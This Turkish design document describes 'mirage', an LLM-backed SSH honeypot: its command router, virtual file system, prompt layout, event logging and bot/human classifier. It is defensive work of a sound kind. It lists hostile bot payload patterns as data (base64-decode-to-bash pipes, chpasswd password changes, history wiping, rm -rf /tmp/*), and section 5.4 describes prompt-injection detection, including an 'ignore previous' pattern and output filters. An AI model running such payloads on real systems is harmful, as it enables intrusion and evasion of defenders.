- Komutlar: `whoami`, `id`, `hostname`, `uname -a/-r/-m/-s`, `uptime`, `w`, `who`, `last -n 5`,
  `free -m/-h`, `df -h`, `nproc`, `lscpu`, `ps aux`, `ip a`, `ip r`, `ifconfig`, `ss -tulpn`, `netstat -tulpn`,
  `crontab -l`, `systemctl list-units --type=service --no-pager`, `cat /proc/version`, `env`, `ls -la`
  (ana dizinlerde), `which` (yaygın araçlar), `history` (boş/kurgu), `lsb_release -a`, `sudo -l` (kurgu),
  `systemd-detect-virt`, `lsmod`, `lsblk`, `hostnamectl`, `dmidecode -t system` (sudo ile).
- Hata senaryoları: yukarıdaki "hata mesajı şablonları" listesi.
- Bash davranışı: bracketed paste dizileri, Tab'a tepki, PS1/PS2 (`script` ile ham terminal kaydı).
- SSH: `ssh -V`, `sshd -T` (sudo), `ssh-audit localhost` çıktısı (fingerprint karşılaştırması için).
- Dosyalar: `/etc/passwd`, `/etc/group`, `/etc/os-release`, `/etc/hosts`, `/etc/hostname`, `/etc/crontab`,
  `/etc/issue`, `/etc/motd` (+ update-motd çıktısı), `/proc/cpuinfo`, `/proc/meminfo`, `/etc/ssh/sshd_config`,
  `/etc/nginx/nginx.conf`.
- Yem dosyaları (sahte içerik, Faz 2'de honeytoken olacak): `~/.bash_history`, `~/.ssh/authorized_keys`,
  `/var/www/html/.env`, `/var/www/html/config.php`, `/etc/mysql/my.cnf`.
- Liste, açık veri setlerinden (Bölüm 13) çıkarılan "en sık komutlar" ile genişletilir.

**Persona tutarlılık testi** (`tests/test_persona_facts.py`, CI'da çalışır; handler biçimleri
`tests/test_handlers.py`): aynı olgu her yerde aynı olmalı —
hostname (prompt, `hostname`, `uname -n`, `/etc/hostname`, `/etc/hosts`), kernel (`uname -r`, `/proc/version`,
MOTD), OS sürümü (`/etc/os-release`, `lsb_release`, `/etc/issue`, MOTD), OpenSSH sürümü (banner, `ssh -V`,
paket listesi), MAC/IP (`ip a`, `ifconfig`), CPU/RAM (bkz. yukarı), `sshd_config` ↔ auth davranışı.

### 5.3 Motor (`engine/`)

#### 5.3.1 Durum (`state.py`, `vfs.py`) — oturum başına
- `cwd`, `user`, `env` (PATH dahil), `history`, son exit status (`$?`).
- **Sanal dosya sistemi:** persona dosyaları (bellekte, salt okunur taban) + saldırganın oluşturduğu/değiştirdiği
  dosyalar (bellek içi overlay). `rm` overlay'de "silindi" işareti koyar. Yollar `PurePosixPath` ile normalize
  edilir (`..`, `.`, `//`), kök dışına çıkılamaz (`/..` = `/`).
- Overlay limitleri (config): oturum başına toplam bayt (varsayılan 1 MB) ve dosya sayısı (varsayılan 200);
  aşılınca gerçekçi `No space left on device`.
- LLM'in bu oturumda ürettiği **yeni olgular** (ör. LLM bir dizinde `backup.tar.gz` gösterdiyse, sonraki `ls`
  aynısını göstermeli).

#### 5.3.2 Yönlendirici (`router.py`)
Satır gelince:
1. Uzunluk sınırı (varsayılan 1024 karakter) aşılırsa → gerçekçi hata, LLM'e gitmez.
2. **Ayrıştırma:** hedef bash'in tamamı değil, **bot payload kalıplarıdır**. Karar (M2b): GPL bağımlılık yok,
   **elle yazılmış küçük tokenizer + parser** (`lexer.py` → `parser.py` → `router.py` yürütücü, `expand.py`
   genişletme). Desteklenmesi gerekenler:
   - `;`, `&&`, `||` (exit status semantiğiyle), `|`,
   - yönlendirmeler: `>`, `>>`, `2>/dev/null`, `>/dev/null 2>&1`, `&>`,
   - `$VAR`, `${VAR}`, `$?`, `~`, basit `*` glob (VFS üzerinde),
   - `$(...)` ve backtick komut ikamesi (iç komut aynı router'dan geçer),
   - kapanmamış tırnak → PS2 devam satırı (5.1); exec / PTY'siz kabukta bash'in EOF hatası,
   - alt kabuk `( )`, grup `{ ;}`, `!`, arka plan `&`, `|&`, `eval`, `source`/`.`.
   Kapsam dışı ama geçerli bash (here-doc, here-string, process substitution, fonksiyon tanımı,
   `if/for/while/case/[[`, `$((...))`, `${x/a/b}`) → bash'e benzeyen sözdizimi hatası (status 2) ve
   `mirage.syntax.unsupported` olayı: hangi kalıpların eksik kaldığı gerçek veriden görülür. Sınırlar:
   iç içe kabuk/`$(...)`/`eval` derinliği 8, satır başına 1000 basit komut, komut çıktısı 1 MB, grup
   iç içeliği 32. `sh` = dash (hata metinleri `sh: N: ...`), `bash -c` hataları `bash: -c: line N: ...`.
3. **Sarmalayıcılar** router'a özyinelemeli geri verilir: `sudo X`, `bash -c '...'`, `sh -c '...'`,
   `env A=1 X`, `nohup X`, `timeout N X`, `busybox X`, `exec X`.
4. Her basit komut için **ilk token**:
   - **Shell builtin** (`cd`, `pwd`, `echo`, `printf`, `export`, `unset`, `exit`, `logout`, `history`,
     `alias`, `type`, `true`, `false`, `source`/`.`) → `state` üzerinden statik.
   - **Basit dosya işlemleri** (`cat`, `ls`, `touch`, `mkdir`, `rm`, `head`, `tail`, `wc`, `cp`, `mv`, `chmod`,
     `chattr`, `grep` basit) → VFS üzerinden statik.
   - **Persona'da hazır çıktısı veya handler'ı olan komut** → `static.py`.
   - **`wget` / `curl` / `tftp` / `ftpget`** → URL'yi IOC olarak logla (`cowrie.session.file_download`),
     **asla indirme**; gerçekçi ağ hatası/zaman aşımı çıktısı.
   - **`base64 -d` / `base64 --decode`** (özellikle `echo ... | base64 -d | bash` kalıbı) → içerik statik
     olarak çözülür, `mirage.ioc.decoded` olarak loglanır; `| bash`/`| sh` varsa çözülen metin router'a geri
     verilir (yine hiçbir şey çalıştırılmaz).
   - **Bilinen bot kalıpları** (`echo "root:x" | chpasswd`, `passwd`, `crontab -`, `chattr -ia`, `ulimit`,
     `kill`/`pkill`, `history -c`, `rm -rf /tmp/*`...) → statik, gerçekçi sessiz başarı.
   - **`sudo`** → persona kuralına göre şifre sor / başarısız ol (şifre loglanır).
   - **Yorumlayıcılar** (`python*`, `perl`, `php`, `node`, `ruby`, `lua`, `mysql -e`, `awk` program metni)
     → **LLM'e gitmez**. Argümansız çağrı gerçekçi bir REPL başlangıcı/hatası; `-c`/`-e`/`-r` ile verilen kod
     için gerçekçi sessiz çıktı veya basit hata.
   - İlk token persona `PATH`'inde **var olan bir program**, hazır çıktısı yok **ve argümanlar doğal dil
     sezgisinden geçti** → **LLM**. Sezgisel: argümanlar toplamı belirli uzunluğu (varsayılan 200 karakter)
     aşıyorsa veya tırnak içi metin çok kelimeli doğal dil oranı yüksekse → LLM yerine genel hata.
   - İlk token PATH'te yok → `<token>: command not found` (etkileşimli; exec'te `bash: line 1: ` önekli) (statik). **Doğal dil cümleleri bu sayede LLM'e
     hiç ulaşmaz.**
5. Karmaşık pipeline'lar: ilk segment PATH'teyse ve yukarıdaki kurallardan geçiyorsa LLM'e gider.
6. Aynı oturumda aynı (cwd, komut) için LLM'den gelen cevap **önbelleğe** alınır ve tekrar kullanılır.
   Ön üretilmiş cevaplar persona'da kalıcıdır (5.3.4).

#### 5.3.3 Statik motor (`static.py`)
Persona `outputs/index.yaml` + `files/` + handler'lar + şablon alanları. Exit status'lar gerçekçi
(ör. olmayan dosyaya `cat` → ref-ubuntu'dan alınmış hata mesajı + 1).

#### 5.3.4 LLM motoru (`llm.py`, `prompts.py`) — son çare
- **İstemci:** `httpx2.AsyncClient` ile Ollama native **`POST /api/chat`**. Senkron istemci kullanılmaz (event
  loop kilitlenir, tüm oturumlar donar).
- İstek başına kontrol edilen alanlar (hepsi config'den; API ayrıntılarını resmi dokümandan doğrula):
  - `stream: true`,
  - `think: false` (thinking modelleri için; qwen3 gibi),
  - `keep_alive` (ör. `"30m"`),
  - `options.num_ctx` (system prompt'un sessizce kesilmemesi için yeterli; ör. 4096),
  - `options.num_predict` (varsayılan **150**),
  - `options.temperature` (düşük; tutarlılık).
- `LLMBackend` Protocol (M3b, `engine/llm.py`): `stream(messages, *, max_tokens, usage=None) ->
  AsyncIterator[str]` + `aclose()`. Timeout istemcide değil, servistedir (`asyncio.timeout`, semafor beklemesi
  dahil); `usage` akış bitince token sayılarıyla (`prompt_eval_count`, `prompt_eval_cached_count`,
  `eval_count`, `done_reason`) doldurulur. Ollama uygulaması `engine/ollama.py`, `FakeLLM` `tests/fakes.py`.
- **Prompt düzeni (KV-cache dostu, `engine/prompts.py`):** 1) sabit önek: system prompt (rol + kurallar +
  persona olguları + persona `llm.notes` + canary) ve persona `llm.examples`'taki ref çıktılarıyla few-shot
  turları → 2) oturum geçmişi: yalnız bu oturumda **LLM'in cevapladığı** son N komut/çıktı (saldırganın
  dosyaya yazdığı veya `echo`'ladığı metin modele gitmez) → 3) **en sona** tarih/saat, kullanıcı/cwd,
  durdurulan servisler, değişen dosya yolları (kısa ve düz olanlar), `STATE` için durum anlık görüntüsü ve
  komut. Sabit kısım her çağrıda birebir aynı kalır; `mirage serve` açılışta öneki bir kez ısıtır (CPU'da ilk
  prefill ~12 sn).
- System prompt kuralları: yalnızca terminal çıktısı üret; açıklama, markdown, kod bloğu yok; persona
  olgularıyla çelişme; bilmediğin şeyi gerçekçi hata ile cevapla.

**Durumdan türetilen programlar (M3 tasarım kuralı)**
- Çıktısı persona olgularından veya oturum durumundan (süreç tablosu, öldürülen servisler, overlay, cwd,
  ortam) **türetilen** programlar (`ss`, `systemctl`, `ps`, `ip`, `df`, `free`, `uptime`, `w`, `who`,
  `hostnamectl`, `uname`, `id` …) **serbest metin üretimi için LLM'e gitmez**: LLM bu durumu bilmez ve
  saldırganın az önce öldürdüğü bir süreci "çalışıyor" gösterebilir.
- Yaygın seçenekler handler'da karşılanır. `ss` (M3a): `-t -u -w -x -0 -l -a -n -p -s -4 -6 -H -V` ve uzun
  biçimleri, her kombinasyonda; sütun düzeni iproute2 6.19'un `render_calc_width` algoritmasıyla (terminal
  genişliği / `$COLUMNS` / kompakt), ref'in root çıktısıyla bayt bayt doğrulandı. Diğer programlar için gerçek
  bot/saldırgan verisinde (CyberLab, M3 ön üretim listesi) sık görülen düzenler.
- Karşılanmayan bir seçenek LLM'e giderse prompt'a ilgili **durum anlık görüntüsü** eklenir (ör. `ss` için
  canlı dinleyen soketler ve sahibi süreçler, `systemctl` için birim durumları, `ps` için süreç tablosu) —
  prompt düzenine uygun olarak en sona, yeni olgular bölümüne. Çıktı bu durumla **çelişmemeli**; çıktı
  filtresi olabildiğince denetler (ör. anlık görüntüde olmayan PID/port/birim adı geçen satır → ret,
  `mirage.llm.blocked`) ve test edilir.
- **M3b uygulaması (`engine/llmstate.py`):** anlık görüntü türleri `processes` (`ps`, `pidof`), `units`
  (`systemctl`, `service`, `journalctl`), `disks` (`lsblk`, `blkid`, `findmnt`, `mount`, `fdisk`). Türü olmayan
  `STATE` programı `unmodelled`. Kontroller: öldürülmüş/var olmayan PID (yeni süreçler için en büyük bilinen
  PID'in üstü serbest), öldürülmüş daemon adı, `pidof`'ta adı tutmayan PID, bilinmeyen birim adı, durdurulmuş
  birim için `active (running)` veya `[ + ]`, bilinmeyen `.service` birimi (hedef/soket/zamanlayıcı serbest),
  bilinmeyen blok aygıtı. Durumu değiştiren biçimler (`systemctl start|stop|restart|enable|disable|mask…`,
  `service X start|stop`, `journalctl --vacuum-*`, aygıtlı `mount`, `-l`'siz `fdisk`) LLM'e gitmez:
  `unmodelled`. `STATE` cevabı önbellekte anlık görüntü metniyle anahtarlanır: durum değişince yeniden sorulur.
- **Prompt'a giren saldırgan metni (M3b incelemesi):** komut satırı (satır sonu/kontrol karakteri, 200+
  karakter, ASCII dışı karakter (homoglif, sıfır genişlikli boşluk), 4+ kelimelik argüman, argümanlar
  boyunca cümle sözcükleri veya injection kalıbı → `unmodelled`),
  cwd (düz değilse en yakın düz üst dizin) ve değişen yollar (en çok 4 bileşen × 32 karakter, cümle değil).
  Model prompt'unu geri yazarsa (`Command: …`, başlıklar, prompt satırları) `prompt_echo` ile reddedilir.
- Bütçe ve önbellek **SSH bağlantısı** başınadır (bir bağlantının kanalları paylaşır).

**Satır tamponlu streaming**
- Token'lar tampona alınır; **tam satır** oluştuğunda satır çıktı filtresinden geçer ve kanala yazılır.
- Satır sonu gelmeden tampon **512 karakteri** (config) aşarsa, o parça filtreden geçirilip yazılır.
- **Canary kayan penceresi:** son yazılan parçanın sonundaki `len(canary) - 1` karakter, bir sonraki parçayla
  birlikte kontrol edilir (iki satıra bölünmüş canary kaçmaz).
- **İlk satır** ret kalıpları açısından en riskli olduğu için, ilk satır tamamlanana (veya 512 karaktere)
  kadar hiçbir şey yazılmaz.
- Filtre bir satırı reddederse: akış kesilir, o ana kadar yazılmamış her şey atılır, satır sonu + gerçekçi
  hata/boş çıktı döner, `mirage.llm.blocked` loglanır. Reddedilen cevap önbelleğe girmez.
- Timeout akış ortasında gelirse: yazılmış kısım kalır, yeni satır + prompt; gösterilen kısım önbelleğe
  girer (aynı komut aynı cevabı verir).
- Model `num_predict` sınırında durursa (`done_reason: length`) yarım son satır gösterilmez.
- **Ctrl+C (M3b eki):** LLM beklenirken motor sink'e `WATCH` gönderir; SSH katmanı (PTY'de) `sleep`'teki
  gibi Ctrl+C dinler, yazılan tuşları tty gibi yankılar. Ctrl+C'de akış iptal edilir (`aclosing` isteği
  kapatır, semafor bırakılır), `^C` basılır, `$?` 130, satırın kalanı çalışmaz; gösterilen kısım ekranda
  kalır ama önbelleğe ve prompt geçmişine girmez (`outcome: interrupted`, üretilen kısım bütçeye yazılır).
  Boru hattı ve `$(...)` içindeki LLM çağrısı da kesilir.
- Satır `<program>: ` ile başlıyorsa stderr'e gider; ilk satır stderr ise exit status 1.
- Filtre (`engine/llmfilter.py`) ayrıca kontrol karakterlerini (ESC dahil) atar, baştaki boş satırları ve
  komutun yankısını düşürür, dejenere tekrarı (`0 0 0 …`, aynı satır 4 kez) reddeder.

**Hafif ön üretim (M3)** — `scripts/pregen.py`:
1. Açık veri setinden (CyberLab) en sık N komut çıkarılır.
2. Bunlardan router'ın **LLM'e yönlendireceği** olanlar (statik/handler karşılığı olmayan) seçilir.
3. Offline olarak LLM'e üretilir (aynı system prompt ve persona ile).
4. Erkan gözden geçirir; onaylananlar persona `outputs/` + `index.yaml`'a **dondurulur** (kaynak: `pregen`).

**Diğer**
- Ollama tarafında modelin bellekte kalması istek başına `keep_alive` ile sağlanır; Windows'ta global ayar için
  `OLLAMA_KEEP_ALIVE` / `OLLAMA_CONTEXT_LENGTH` kullanıcı ortam değişkenleri — README'de anlatılır.
- Model **M0'da ölçülür, M3'te seçilir** (aday: `qwen3:4b`, `qwen2.5-coder:3b`). Seçim config'de, kodda sabit değil.
  **M3b kararı: `qwen2.5-coder:3b`** (gerekçe `STATUS.md` M3b bölümünde).

#### 5.3.5 Model ölçümü (`scripts/bench_llm.py`, M0)
- Bağımsız script (uygulama koduna bağlı değil), `httpx2` + native `/api/chat`.
- Parametreler: `--models qwen3:4b,qwen2.5-coder:3b` (liste, genişletilebilir), `--host`, `--runs`, `--num-ctx`,
  `--num-predict`, `--out results.csv`.
- Örnek persona-benzeri system prompt + temsilî komutlar (`lsblk`, `docker ps`, `cat /var/log/nginx/error.log`,
  `systemctl status mysql`, `apt list --installed | head`...).
- Ölçülen: model yükleme süresi, ilk token süresi (TTFT), prompt değerlendirme tok/s (prefill), üretim tok/s,
  toplam süre; **soğuk** (ilk çağrı) ve **sıcak** (aynı prefix tekrar — KV cache etkisi) ayrı.
- **Thinking kontrolü:** her cevapta `message.thinking` alanının boş olduğu ve içerikte `<think>` bulunmadığı
  doğrulanır; aksi hâlde satır "THINKING ON" olarak işaretlenir.
- Çıktı: terminalde tablo + CSV; örnek cevaplar kalite değerlendirmesi için ayrı dosyada.
- Ölçüm Erkan tarafından **prizdeyken** yapılır; sonuçlar `docs/bench/` altına kaydedilir.

### 5.4 LLM guardrail'leri (prompt injection + DoS)
Katmanlı savunma:
1. **Doğal dil LLM'e ulaşmaz** (router: PATH kuralı + yorumlayıcıların dışlanması + argüman sezgiseli).
   `echo` içeriği ve saldırganın yazdığı dosyalar statik işlenir, modele gitmez.
2. **Kaynak sınırları** (hepsi config'den):
   - adil kuyrukla (`ModelQueue`, M8a) aynı anda en fazla **1** LLM çağrısı (bekleyen oturum da timeout'a tabi),
   - çağrı başına timeout (varsayılan 20 sn, semafor beklemesi dahil; M3b ölçümü: 150 token'lık cevap ~9–10 sn,
     anlık görüntülü `STATE` cevabı ~15 sn); aşılırsa komut türüne uygun gerçekçi çıktı (çoğu zaman boş),
   - oturum başına LLM çağrı bütçesi (varsayılan 20) ve token bütçesi (varsayılan 8000; üretilen + önbellekten
     gelmeyen prompt token'ları); bütçe bitince o oturumda LLM'e gidecek komutlar boş çıktı verir (route
     `pending`, bir kez `mirage.llm.blocked` `budget_calls`/`budget_tokens`); önbellekteki cevaplar kalır,
   - kaynak adres başına kayan pencerede çağrı ve token bütçesi, giriş satırı başına çağrı sınırı (M8a),
   - `num_predict` (varsayılan 150), girdi uzunluk sınırı.
3. **Çıktı filtresi** (satır bazında, 5.3.4): "As an AI", "I cannot", "I'm sorry", "language model", markdown
   çitleri (```), `<think>` vb. kalıplar veya **canary dizesi** → reddet, gerçekçi hata, `mirage.llm.blocked`.
   Canary, system prompt'a gömülü rastgele bir dizedir (kurulum başına config'den).
4. **Saldırıyı veriye çevir:** injection'a benzeyen girdiler (talimat kalıpları, "ignore previous" vb.)
   `mirage.injection.suspected` olarak loglanır → sınıflandırıcı sinyali.

System prompt sızsa bile içinde gizli anahtar/şifre bulunmaz; en kötü durumda "bu bir honeypot" bilgisi açığa çıkar.

---

## 6. Olay log'u (`storage/events.py`)

- Format: **JSON Lines**, `data/logs/mirage.json` (satır başına bir olay). Döndürme ve saklama: §11 M8a.
- **Cowrie uyumlu** alan ve olay adları kullanılır; Cowrie için yazılmış araçlar ve açık Cowrie veri setleri aynı
  analiz koduyla okunur. Cowrie'de karşılığı olan olayların alan adları Cowrie kaynağından doğrulanır.
- Ortak alanlar: `eventid`, `timestamp` (ISO-8601 UTC, mikro saniye), `session`, `src_ip`, `src_port`,
  `dst_ip`, `dst_port`, `sensor`; kanal olaylarında `channel_id`.
- Saldırgan verisi JSON'a `json.dumps` ile yazılır (log injection yok); terminalde gösterim `render.py` ile.
- **Kademeli oturum log limiti** — log'u şişiren saldırgan önce en az değerli veriyi kaybeder:

  | Kademe | Olaylar | Sınır (config, varsayılan) |
  |---|---|---|
  | `always` | `cowrie.session.connect`, `cowrie.session.closed` | yok, her zaman yazılır |
  | `critical` | `cowrie.login.*`, `cowrie.command.input`, `cowrie.session.file_download`, `mirage.ioc.decoded` | ayrı sayaç, `log_critical_limit_bytes` (10 MB) |
  | `normal` | diğer her şey (`mirage.command.output`, `mirage.llm.*`, kanal/istek olayları...) | genel sayaç, `log_session_limit_bytes` (5 MB) |
  | `raw` | `mirage.input.raw`, `cowrie.client.size` | genel sayaç, `log_raw_limit_bytes` (1 MB) |

  `raw` ve `normal` aynı genel sayacı paylaşır: sayaç 1 MB'ı geçince ham girdi, 5 MB'ı geçince çıktı ve diğer
  normal olaylar düşer. Her kademe için **bir kez** `mirage.log.truncated` (`tier`, `limit_bytes`) yazılır.
  Kural: `raw ≤ session ≤ critical`. Oturum kapanınca sayaçlar serbest bırakılır.

| eventid | Ek alanlar |
|---|---|
| `cowrie.session.connect` | `protocol: ssh` |
| `cowrie.client.version` | `version` |
| `cowrie.login.failed` / `cowrie.login.success` | `username`, `password` |
| `mirage.auth.publickey` | `username`, `key_type`, `key_fingerprint` |
| `mirage.channel.open` | `channel_type`, `pty_requested`, `term_type`, `term_size`, `command` (exec) |
| `cowrie.client.size` | `width`, `height` (pencere boyutu değişimi) |
| `cowrie.client.var` | `name`, `value` (env isteği; reddedildi) |
| `cowrie.direct-tcpip.request` | `dest_host`, `dest_port`, `orig_host`, `orig_port` (reddedildi). Cowrie `dst_ip`/`dst_port` kullanır; bunlar bizde ortak alan (honeypot adresi) olduğu için çakışmamak adına farklı ad seçildi |
| `mirage.request.rejected` | `kind` (`tcpip-forward`/`agent`/`x11`/...), `detail` |
| `cowrie.command.input` | `input`, `route` (`builtin`/`static`/`vfs`/`handler`/`pregen`/`llm`/`pending`/`unmodelled`/`not_found`/`blocked`; M1'de geçici `echo`), `pasted` |
| `mirage.command.output` | `input`, `output_len`, `latency_ms`, `route`, `exit_status` |
| `mirage.input.raw` | `len`, `backspaces`, `tabs`, `arrows`, `controls`, `paste`, `ts_delta_ms` (içerik yok) |
| `cowrie.session.file_download` | `url`, `outfile` (indirilmez), `source: llm` (LLM metninden gelmiş olabilir, M8a) |
| `mirage.ioc.decoded` | `encoding` (`base64`), `decoded` (kısaltılmış), `sha256`, `source: llm` (aynı) |
| `mirage.syntax.unsupported` | `input` (en çok 1024 karakter), `construct` (ör. `keyword for`, `here-document`) |
| `mirage.transfer.rejected` | `kind: scp/sftp`, `detail` |
| `mirage.llm.call` | `model`, `prompt_tokens`, `cached_prompt_tokens`, `completion_tokens`, `latency_ms`, `ttft_ms` (semafor alındıktan sonra), `wait_ms` (semafor), `cached` (bağlantı önbelleği), `outcome` (`ok`/`cache`/`timeout`/`blocked`/`error`/`cancelled`/`interrupted`) |
| `mirage.llm.blocked` | `reason` (`refusal`, `markdown`, `thinking`, `canary`, `repetition`, `prompt_echo`, `contradiction:<tür>`, `budget_calls`, `budget_tokens`; M8a: `source_calls`, `source_tokens`, `queue_full`, `line_calls`, `nested`) |
| `mirage.injection.suspected` | `input`, `pattern` |
| `mirage.log.truncated` | `tier` (`raw`/`normal`/`critical`), `limit_bytes` |
| `mirage.connection.dropped` | oturumsuz özet: `counts` (`max_startups`/`max_connections`/`max_connections_per_source` → sayı), `src_ips` (en çok 20), `interval_seconds` |
| `cowrie.session.closed` | `duration` |

---

## 7. Saldırgan sınıflandırması (`analysis/`)

Faz 1: **kural tabanlı, gerekçeli.** Çıktı sınıfları: `bot`, `human`, `unknown`.

- Her kural `bot` / `human` / `n/a` ve **gerekçe metni** döndürür. `n/a` kimsenin lehine sayılmaz.
- Uygulanabilir kural sayısı < 2 ise sonuç `unknown`.
- Ağırlıklar config'den; başlangıçta eşit. **Eşit oy → `unknown`** (gerekçede belirtilir).
- **Shell/exec açmamış oturumlar** (sadece giriş denemesi): sınıf `unknown`, bayrak `auth_only`; raporda giriş
  denemeleri özeti (kullanıcı/şifre listesi, deneme hızı) gösterilir. Port yönlendirme isteyen oturumlar
  `forwarding_attempt` bayrağı alır.
- Analiz hem mirage hem **Cowrie** JSONL okur (açık veri setleri). Cowrie verisinde tuş verisi yoktur → R2 `n/a`.

| # | Kural | Bot sinyali | İnsan sinyali |
|---|---|---|---|
| R1 | Komutlar arası süre (medyan) | < 1.5 sn (M4 kalibrasyonu; tek exec isteği yalnız R4'te sayılır) | > 2.0 sn ve değişken |
| R2 | Tuş vuruşu dinamiği (sadece PTY) | 10+ karakterlik komutlar tek parçada, bracketed paste işareti yok, oturum boyunca hiç backspace yok | karakterler ayrı parçalarda, değişken aralık, düzeltmeler, Tab basışları, pencere boyutu değişimi |
| R3 | İstemci banner'ı | `libssh`, `paramiko`, `Go`, `AsyncSSH`, `JSCH` vb. kütüphaneler | — (OpenSSH/PuTTY → `n/a`) |
| R4 | Davranış | girişten hemen sonra `;`/`&&`/`|` ile 3+ komutluk tek satır payload; PTY istemeden exec | önceki çıktıya bağlı keşif (ör. `ls` → listedeki dizine `cd`) |

Notlar:
- **Bracketed paste** işaretli parçalar R2'de "yapıştırma" olarak ayrılır: yapıştıran insan ile tek parça
  gönderen bot böylece ayrışır. Yapıştırma tek başına `bot` sinyali değildir.
- **OpenSSH 9.5+** istemciler etkileşimli trafikte tuş zamanlamasını ~20 ms'ye kuantize eder ve SSH seviyesinde
  chaff paketleri ekler (chaff uygulamaya ulaşmaz, ama aralıklar bozulur). R2 eşikleri gerçek ölçümle kalibre edilir.
- **LLM ajanı adayı** (`flags: ["llm_agent_candidate"]`): R4 "insan" (çıktıya bağlı karar) iken komutlar
  tek parça/düzeltmesiz (R2 "bot") **veya** istemci bir kütüphane (R3 "bot") ve komutlar arası süre birkaç saniye
  düzeyinde düzenli. Faz 2'de üçüncü sınıf olur.
- Eşikler başlangıç değeridir; açık veri seti (R1, R3, R4) ve ilk gerçek oturumlarla ayarlanır.
- R1'i Erkan'ın kendisinin yazması M4 başında konuşulacak. (M4'te ajan yazdı; Erkan isterse
  `analysis/classifier.py::r1_timing`'i alıştırma olarak yeniden yazar, testler `tests/test_analysis.py`'de.)

**M4 uygulaması (`analysis/features.py`, `classifier.py`, `report.py`):**
- **Okuma:** mirage JSONL, Cowrie JSONL (v2.0–2.2 `version: "b'SSH-2.0-…'"`, ana dal `duration_ms`,
  `cowrie.client.fingerprint`), `.gz` ve **CyberLab** veri seti biçimi (tek JSON dizisi, satır başına bir
  oturum `{"<id>": [olay…]}`, düzleştirilmiş şema: `session_id`, `src_ip_identifier`, `ssh_client_version`,
  komut yalnız `message: "CMD: …"`'da). Satır 1 MB'tan uzunsa atlanır; alanlar tür denetimli ve kısaltılır;
  oturum başına en çok 2000 komut/giriş/tuş parçası; log başına en çok 200 000 oturum (aşılırsa CLI not
  düşer). 1970 öncesi/9999 sonrası zaman damgaları ve bir günden uzun `latency_ms` yok sayılır; kanal türü
  yalnız `shell`/`exec`/`subsystem`. R4'ün yazım sezgileri 512 karakterden uzun satırlara bakmaz (yapıştırılmış
  payload; CPU sınırı).
- **Oylama:** tek satırlık oturumda R1 `n/a` (aynı kanıt, PTY'siz exec, yalnız R4'te bir oy); ağırlığı 0
  olan kural oy vermez ve "uygulanabilir" sayılmaz; ağırlıklar sonlu ve negatif olmayan sayılar.
- **Zaman:** mirage komut girdisini çıktıyla birlikte (çalıştıktan sonra) loglar; gönderilme anı =
  `mirage.command.output` zamanı − `latency_ms`. R1 aralığı = önceki satırın bitişi → sonraki satırın
  gönderilmesi (düşünme + yazma; LLM bekleme süresi hariç). Cowrie'de girdi alınınca loglanır: ardışık girdiler.
- **Cowrie'de exec:** exec olayı yok; PTY isteği `cowrie.client.size` olarak loglanır. PTY'siz komutlar exec
  sayılır (CyberLab'da komut çalıştıran 2522 oturumun 1'inde `client.size` vardı).
- **R2:** PTY'li kanallarda `mirage.input.raw`: yapıştırılmamış parçalardan ≥10 karakterlikler "tüm satır",
  ≤3 karakterlikler "tuş tuş". Bot: karakterlerin ≥%80'i tüm satır ve hiç düzeltme/Tab/boyut değişimi yok.
  İnsan: ≥%50 tuş tuş ve (backspace/ok tuşu, Tab, pencere boyutu değişimi veya değişken tuş aralığı cv ≥ 0.3).
  Yalnız yapıştırma → `n/a`.
- **R3:** kütüphane alt dizeleri (config `client_libraries`), birebir bot banner'ları (`SSH-2.0-PUTTY`) ve
  `SSH-` ile başlamayan banner (protokol yoklaması) → `bot`.
- **R4 bot:** ilk satır ≥3 basit komut zinciri (`;`, `&&`, `||`, `|`, `&`; tırnak duyarlı) ve girişten ≤10 sn
  sonra, veya tüm satırlar PTY'siz exec. **R4 insan:** önceki çıktıya bağlı adım (bir listeleme komutundan
  sonra daha önce yazılmamış, iyi bilinen olmayan bir adın göreli yolla ya da listelenmiş bir dizin altında
  kullanılması: `ls` → `cat config.php`, `ls /home` → `cat /home/deploy/…`) veya yanlış yazılan komutun
  düzeltilmesi (`sl` bulunamadı → `ls`). İkisi birden → `n/a` (karışık).
- **Bayraklar:** `auth_only` (hiç shell/exec kanalı yok; Cowrie'de komut ve PTY yok), `forwarding_attempt`,
  `injection_attempt`, `llm_agent_candidate` (R4 insan ve (R2 bot veya R3 bot + medyan aralık 1–60 sn)).
- **Kalibrasyon (CyberLab, 2019-10-25 + 2020-02-29, 135 584 oturum, 2522'si komutlu):** botlar çoğunlukla
  her komut için ayrı exec kanalı açar; ardışık komutlar arası medyan p50 0.9 sn, p90 1.6 sn (%63'ü 0.5–1.5
  sn). Başlangıç eşikleri (bot < 0.5, insan > 1.5) bu oturumların %37'sini `unknown` bırakıyordu; **bot < 1.5,
  insan > 2.0** ile komutlu oturumların 2486'sı `bot`, 35'i `unknown` (28'i OpenSSH ya da banner'sız
  istemciyle tek satırlık exec: yalnız R4 uygulanabilir; 7'si R1 insan – R4 bot eşitliği), 1'i `human`
  (logları elle silen bir PuTTY oturumu). R4 keşif sezgisinin bot betiklerindeki yanlış pozitifleri (mutlak yollu önceden bilinen adlar,
  `LC_ALL=C` önekleri, aynı satırda sonra oluşturulan dosya, `chmod` kipi) bu veriyle ayıklandı. Cowrie'nin
  60 sn exec zaman aşımı ~60 sn'lik düzenli aralıklar üretir (R1 `n/a`). İnsan oturumu bu veride neredeyse
  yok: insan eşikleri hâlâ gerçek oturumlarla doğrulanmalı.

`mirage report <session_id>` çıktısı (terminal, `render.py` ile güvenli): oturum özeti (kaynak, süre, istemci,
kanal tipleri, giriş bilgisi), komut zaman çizelgesi (route, gecikme, exit status), indirme denemeleri ve çözülen
payload'lar (IOC), reddedilen istekler, sınıf + her kuralın sonucu ve gerekçesi, bayraklar. `--json` seçeneği;
`mirage report --list` son oturumları listeler (`--limit`, varsayılan 20); `--log <yol>` başka bir (ör. Cowrie)
log dosyası okur; oturum kimliğinin tekil bir öneki yeterlidir. Eşikler ve ağırlıklar `config.yaml`
`analysis` bölümünden (dosya yoksa varsayılanlar). `scripts/bot_sim.py` (paramiko) test botudur.

---

## 8. Güvenlik kuralları (kesin)

1. **Saldırgan girdisi asla çalıştırılmaz:** `subprocess`, `os.system`, `eval`, `exec`, shell çağrısı yok.
   Girdi sadece string olarak işlenir.
2. **Gerçek dosya sistemine erişim yok:** VFS tamamen bellek içindedir; saldırgan yolu hiçbir zaman gerçek bir
   yola çevrilmez. Persona yüklenirken symlink'ler ve `files/` dışına çıkan yollar reddedilir. Path traversal
   testleri yazılır.
3. **Saldırgan girdisinden dışa ağ bağlantısı yok:** `wget`/`curl` URL'leri sadece loglanır; port yönlendirme,
